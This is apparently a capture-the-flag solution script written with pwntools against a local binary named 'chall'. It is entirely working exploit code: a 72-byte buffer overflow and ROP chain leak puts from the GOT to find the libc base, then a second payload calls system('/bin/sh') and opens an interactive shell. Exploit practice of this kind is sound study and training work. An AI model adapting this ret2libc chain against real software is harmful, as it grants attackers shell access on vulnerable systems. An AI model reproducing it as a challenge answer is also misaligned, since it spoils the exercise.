from pwn import *

context.binary = elf = ELF('./chall')
# context.log_level = 'debug'
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)

p = process(elf.path)

payload = flat(
    b'A' * 72,
    elf.symbols['helper'], # pop rdi; ret
    elf.got['puts'],
    elf.plt['puts'],
    elf.symbols['main']
)

p.sendline(payload)

p.recvuntil(b'Nggak jadi deh rame\n')

leak = p.recvline().strip()
puts_leak = u64(leak.ljust(8, b'\x00'))

log.success(f"puts leak: {hex(puts_leak)}")

libc.address = puts_leak - libc.sym['puts']

system = libc.sym['system']
binsh = next(libc.search(b'/bin/sh'))

log.success(f"libc base: {libc.address:#x}")
log.success(f"system:    {system:#x}")
log.success(f"/bin/sh:   {binsh:#x}")

rop = ROP(elf)
ret = rop.find_gadget(['ret'])[0]

log.info(f"ret gadget: {hex(ret)}")

payload2 = flat(
    b'A' * 72,
    ret,
    elf.symbols['helper'],  # pop rdi; ret
    binsh,
    system
)

p.sendline(payload2)

p.interactive()